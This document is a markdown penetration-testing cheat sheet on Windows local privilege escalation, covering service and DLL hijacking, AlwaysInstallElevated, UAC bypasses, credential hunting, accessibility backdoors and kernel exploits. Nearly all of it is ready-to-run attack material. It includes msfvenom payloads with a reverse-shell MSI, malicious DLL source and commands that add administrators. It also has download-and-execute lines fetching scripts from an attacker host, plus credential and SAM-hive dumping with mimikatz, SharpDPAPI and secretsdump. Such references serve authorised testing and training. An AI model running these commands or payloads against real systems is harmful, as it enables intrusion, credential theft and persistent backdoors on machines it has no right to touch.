# Windows Local Privilege Escalation

Local Windows privilege escalation paths beyond token/Potato impersonation: services, DLL hijacking, `AlwaysInstallElevated`, scheduled tasks, autoruns, UAC bypasses, stored credentials, WSL, accessibility/IFEO, third-party app CVEs, and local kernel exploits (`PrintNightmare`, `HiveNightmare`).

> Start with [Checklist](checklist.md) for initial triage and [Tokens & Potato Attacks](tokens-and-potatoes.md) if `SeImpersonatePrivilege` or `SeDebugPrivilege` is present.

---

## Service Misconfigurations

### Unquoted Service Paths

When a service binary path contains spaces and is unquoted, Windows searches each space-delimited prefix before reaching the real executable.

```cmd
sc qc <SERVICE_NAME>
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows\\" | findstr /i /v """"
icacls "C:\Program Files\<SERVICE_DIR>"
.\accesschk64.exe /accepteula -ucqv "<SERVICE_NAME>"
```

```powershell
Get-CimInstance -ClassName Win32_Service | Where-Object {
    $_.PathName -notmatch '^"' -and $_.PathName -notmatch '^C:\\Windows\\' -and $_.PathName -match ' '
} | Select-Object Name, DisplayName, PathName, StartName, State, StartMode
Get-ServiceUnquoted
```

```bash
msfvenom -p windows/exec CMD='net localgroup administrators <USERNAME> /add' -f exe-service -o Common.exe
```

```cmd
copy Common.exe "C:\Program Files\<SERVICE_DIR>\Common.exe"
sc stop "<SERVICE_NAME>" & sc start "<SERVICE_NAME>"
```

### Writable Service Binary

```cmd
.\accesschk64.exe /accepteula -wvu "C:\Program Files\<SERVICE_DIR>"
icacls "C:\path\to\service.exe"
copy "C:\path\to\service.exe" "C:\Windows\Temp\service.exe.bak"
copy /y C:\Windows\Temp\payload.exe "C:\path\to\service.exe"
sc stop "<SERVICE_NAME>" & sc start "<SERVICE_NAME>"
```

```powershell
Get-ModifiableServiceFile
```

### Weak Service Permissions (`SERVICE_CHANGE_CONFIG` / `SERVICE_ALL_ACCESS`)

```cmd
.\accesschk64.exe /accepteula -uwcqv "Authenticated Users" *
.\accesschk64.exe /accepteula -uwcqv "Everyone" *
.\accesschk64.exe /accepteula -uwcqv "BUILTIN\Users" *
sc config "<SERVICE_NAME>" binpath= "net localgroup administrators <USERNAME> /add"
sc stop "<SERVICE_NAME>" & sc start "<SERVICE_NAME>"
```

```powershell
Get-ModifiableService
Invoke-ServiceAbuse -Name '<SERVICE_NAME>' -Command 'net localgroup administrators <USERNAME> /add'
```

### Service Registry Permissions (`ImagePath`)

```powershell
Get-Acl 'HKLM:\System\CurrentControlSet\Services\<SERVICE_NAME>' | Format-List *
Get-ModifiableRegistryAutoRun
```

```cmd
.\accesschk64.exe /accepteula -kvwsu "Everyone" HKLM\SYSTEM\CurrentControlSet\Services
reg add "HKLM\System\CurrentControlSet\Services\<SERVICE_NAME>" /v ImagePath /t REG_EXPAND_SZ /d "C:\Windows\Temp\payload.exe" /f
sc stop "<SERVICE_NAME>" & sc start "<SERVICE_NAME>"
```

---

## DLL Hijacking & Writable `PATH`

Standard search order (with `SafeDllSearchMode` on): application directory -> `System32` -> `System` -> `Windows` -> CWD -> `%PATH%`. Detect missing DLLs via ProcMon (`Operation = LoadImage`, `Result = NAME NOT FOUND`, `.dll` in a writable dir) or check `hijacklibs.net`. Frequent targets include `VERSION.dll`, `WINHTTP.dll`, `WLBSCTRL.dll` (`IKEEXT`), `TSMSISrv.dll`, `CRYPTBASE.dll`, `DNSAPI.dll`, and `CRYPTSP.dll` (`sysprep`).

```powershell
Find-ProcessDLLHijack
Find-PathDLLHijack
$env:PATH.Split(';') | ForEach-Object { icacls $_ 2>$null | Select-String '(F)|(M)|(W)' }
```

```cmd
strings "C:\Program Files\<APP_DIR>\<BINARY>.exe" | findstr /i "\.dll"
listdlls.exe <PROCESS_NAME>
icacls "C:\Program Files\<APP_DIR>\"
```

```c
// evil.c — Cross-compile: x86_64-w64-mingw32-gcc evil.c -shared -o hijackme.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        system("cmd /c net localgroup administrators <USERNAME> /add");
    }
    return TRUE;
}
```

```bash
x86_64-w64-mingw32-gcc evil.c -shared -o hijackme.dll
```

---

## `AlwaysInstallElevated`

If **both** `HKLM` and `HKCU` values are `0x1`, any user can install an `.msi` package as `SYSTEM`.

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

```powershell
Get-RegistryAlwaysInstallElevated
Write-UserAddMSI
```

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f msi -o shell.msi
```

```cmd
msiexec /quiet /qn /i C:\Windows\Temp\shell.msi
```

---

## Autorun, Startup Folders & Scheduled Tasks

### Startup & Registry Autoruns

```cmd
icacls "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
dir "C:\Users\%USERNAME%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKLM\SYSTEM\CurrentControlSet\Control\Session Manager /v BootExecute
accesschk64.exe /accepteula -uvwqk "HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
copy C:\Windows\Temp\payload.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\update.exe"
```

### Scheduled Tasks

```cmd
schtasks /query /fo LIST /v | findstr /i "Task Name\|Run As\|Status\|Task To Run"
icacls "C:\path\to\task_script.bat"
accesschk64.exe /accepteula -qvw "C:\path\to\task_binary.exe"
schtasks /run /tn "<TASK_NAME>"
```

```powershell
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft\*' -and $_.State -ne 'Disabled' } |
    ForEach-Object { [PSCustomObject]@{ Name=$_.TaskName; RunAs=$_.Principal.UserId; Execute=($_.Actions | Select-Object -First 1).Execute } }
Get-ModifiableScheduledTaskFile
Get-WinEvent -LogName 'Microsoft-Windows-TaskScheduler/Operational' | Where-Object { $_.Message -match '<TASK_NAME>' }
```

---

## Credential Hunting

### Credential Manager, `RunAs` & Vault

```cmd
cmdkey /list
runas /savecred /user:<DOMAIN>\<USERNAME> "cmd.exe"
runas /netonly /user:<DOMAIN>\<USERNAME> "cmd.exe"
.\mimikatz.exe "vault::list" "vault::cred /patch" exit
```

```powershell
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]
(New-Object Windows.Security.Credentials.PasswordVault).RetrieveAll() | ForEach-Object { $_.RetrievePassword(); $_ }
```

### `Unattend.xml`, Registry, GPP, Configs, History & Wi-Fi

```cmd
:: Unattended installation files (decode <Password><Value> Base64)
type C:\Windows\Panther\Unattend.xml 2>nul
type C:\Windows\Panther\Unattended.xml 2>nul
type C:\Windows\Panther\Unattend\Unattended.xml 2>nul
type C:\Windows\System32\Sysprep\unattend.xml 2>nul
type C:\unattend.xml 2>nul & type C:\autounattend.xml 2>nul

:: IIS, database configs, Git, Jenkins, Ansible, SSH, Sticky Notes
type C:\inetpub\wwwroot\web.config 2>nul
type C:\Windows\System32\inetsrv\config\applicationHost.config 2>nul
findstr /si "password|connectionString|DB_PASSWORD" C:\*.config C:\*.ini C:\*.xml C:\*.php 2>nul
dir /s /b C:\*.git C:\*SiteList.xml* C:\*Jenkins*credentials.xml C:\*vault.yml C:\*id_rsa* C:\*.pem C:\*.ppk 2>nul
type "%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" 2>nul

:: Registry stored creds (Winlogon Autologon, PuTTY, WinSCP, VNC, SNMP)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s 2>nul
reg query "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" /s 2>nul
reg query "HKLM\SOFTWARE\ORL\WinVNC3\Password" 2>nul
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s 2>nul
reg query HKLM /f password /t REG_SZ /s 2>nul

:: Wi-Fi plaintext keys & GPP SYSVOL XML
netsh wlan show profiles
netsh wlan show profile name="<WIFI_PROFILE>" key=clear
findstr /S /I cpassword \\<DOMAIN>\SYSVOL\<DOMAIN>\Policies\*.xml 2>nul
```

```powershell
# Decode Unattend Base64 password
[System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('<BASE64_PASSWORD>'))

# All users' PowerShell history & sticky notes
Get-ChildItem C:\Users -Directory | ForEach-Object {
    $h = "$($_.FullName)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    if (Test-Path $h) { Write-Host "=== $($_.Name) ==="; Get-Content $h }
}

# DPAPI secrets (SharpDPAPI) & GPP
.\SharpDPAPI.exe credentials
.\SharpDPAPI.exe rdg
.\SharpDPAPI.exe chrome
Get-CachedGPPPassword
```

```bash
# Linux GPP decrypt (MS14-025 static AES key) & browser decrypt
gpp-decrypt '<CPASSWORD_VALUE>'
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_password
```

---

## UAC Bypass

UAC bypasses remove the elevation prompt when an account is **already** in `BUILTIN\Administrators` running at `Medium Mandatory Level`.

```cmd
whoami /groups | findstr /i "integrity\|Administrators"
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
```

```powershell
# 1. fodhelper.exe / ComputerDefaults.exe (HKCU ms-settings) — remove key afterward
New-Item 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' -Force
New-ItemProperty -Path 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' -Name 'DelegateExecute' -Value '' -Force
Set-ItemProperty -Path 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' -Name '(default)' -Value 'C:\Windows\Temp\shell.exe' -Force
Start-Process 'C:\Windows\System32\fodhelper.exe' -WindowStyle Hidden
Remove-Item 'HKCU:\Software\Classes\ms-settings\' -Recurse -Force

# 2. eventvwr.exe (HKCU mscfile)
New-Item 'HKCU:\Software\Classes\mscfile\Shell\Open\command' -Force
Set-ItemProperty -Path 'HKCU:\Software\Classes\mscfile\Shell\Open\command' -Name '(default)' -Value 'C:\Windows\Temp\shell.exe' -Force
Start-Process 'C:\Windows\System32\eventvwr.exe' -WindowStyle Hidden

# 3. sdclt.exe (App Paths control.exe)
New-Item 'HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe' -Force
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe' -Name '(default)' -Value 'C:\Windows\Temp\shell.exe' -Force
Start-Process 'C:\Windows\System32\sdclt.exe' -WindowStyle Hidden
```

```cmd
:: 4. Disk Cleanup SilentCleanup task (%WINDIR% hijack -> places binary at C:\loot\System32\cleanmgr.exe)
set __COMPAT_LAYER=RunAsInvoker
set WINDIR=C:\loot
schtasks /run /tn \Microsoft\Windows\DiskCleanup\SilentCleanup /I

:: 5. cmstp.exe INF bypass & UACME (Akagi64)
cmstp.exe /ni /s C:\Windows\Temp\payload.inf
.\Akagi64.exe 33 C:\Windows\Temp\shell.exe
```

---

## Accessibility Backdoors, Named Pipes, WSL & App CVEs

### Accessibility Binaries & IFEO Debugger (`T1546.012`)

With `SYSTEM` or `SeTakeOwnershipPrivilege`/`SeRestorePrivilege`, replacing `sethc.exe` (`5x Shift`), `utilman.exe` (`Win+U`), `osk.exe`, `magnify.exe`, or `narrator.exe` (or setting an IFEO `Debugger` value) launches `cmd.exe` as `SYSTEM` at the logon screen:

```cmd
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /f
```

### Writable Named Pipes

```cmd
.\pipelist.exe /accepteula
.\accesschk64.exe /accepteula -w \pipe\
```

### Windows Subsystem for Linux (WSL)

```cmd
where wsl & wsl --list --verbose
dir \\wsl$\Ubuntu\etc\
wsl -u root -e bash -c "whoami; ls /mnt/c/Users/Administrator/"
```

### Vulnerable Third-Party Applications (Common Enterprise Paths)

| Product | Reference / Pattern |
|---|---|
| **Druva inSync (< 6.6.3)** | `CVE-2020-5752` (`inSyncCPHwnet64.exe` pipe -> `SYSTEM`) |
| **PaperCut MF/NG** | `CVE-2023-27350` (unauthenticated RCE -> `SYSTEM`) |
| **Tenable Nessus Agent** | `CVE-2021-20099` (local PrivEsc) |
| **XAMPP / ManageEngine** | Legacy Apache running as `SYSTEM`; Desktop Central / ServiceDesk Plus CVEs |

---

## `HiveNightmare`, `PrintNightmare`, Kernel Exploits & AppLocker

### `HiveNightmare` / SeriousSAM (`CVE-2021-36934`)

```cmd
icacls C:\Windows\System32\config\SAM
vssadmin list shadows
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\Windows\Temp\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\Windows\Temp\SYSTEM
.\HiveNightmare.exe
```

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

### `PrintNightmare` (`CVE-2021-1675` / `CVE-2021-34527`)

```cmd
sc query Spooler
wmic qfe get Caption,HotFixID | findstr "KB5004945\|KB5004946\|KB5004947\|KB5004948\|KB5004949\|KB5004950"
```

```powershell
Import-Module .\CVE-2021-1675.ps1
Invoke-Nightmare -NewUser '<BACKDOOR_USER>' -NewPassword '<PASSWORD>' -DriverName 'PrintMe'
```

```bash
python3 PrintNightmare.py '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>' '\\<ATTACKER_IP>\share\evil.dll'
```

### Kernel Exploits (Last Resort — Verify KBs First)

```cmd
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
wmic qfe get HotFixID,InstalledOn
.\Watson.exe
```

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<ATTACKER_IP>/Sherlock.ps1'); Find-AllVulns
IEX (New-Object Net.WebClient).DownloadString('http://<ATTACKER_IP>/MS16-032.ps1'); Invoke-MS16-032 -Application cmd.exe -commandline '/c <COMMAND>'
```

Common CVEs to cross-check against `Watson` / `wes.py`: `MS08-067`, `MS09-012`, `MS10-059`, `MS11-011`, `MS13-005`, `MS14-058`, `MS15-051`, `MS16-032` (`KB3143141`), `MS16-135`, `MS17-010`, `CVE-2019-0803`, `CVE-2019-1388`, `CVE-2020-0796` (SMBGhost), `CVE-2021-1732`, `CVE-2022-21882`, `CVE-2022-21999` (SpoolFool), `CVE-2023-21768` (`AFD.sys`).

### AppLocker Bypass & BYOVD

```powershell
Get-AppLockerPolicy -Effective -Xml
.\msbuild.exe payload.csproj
.\InstallUtil.exe /logfile= /LogToConsole=false /U payload.exe
regsvr32 /s /n /u /i:http://<ATTACKER_IP>/payload.sct scrobj.dll
mshta.exe http://<ATTACKER_IP>/payload.hta
```

```cmd
.\kdu.exe -prv 6 -ps <TARGET_PID>
```
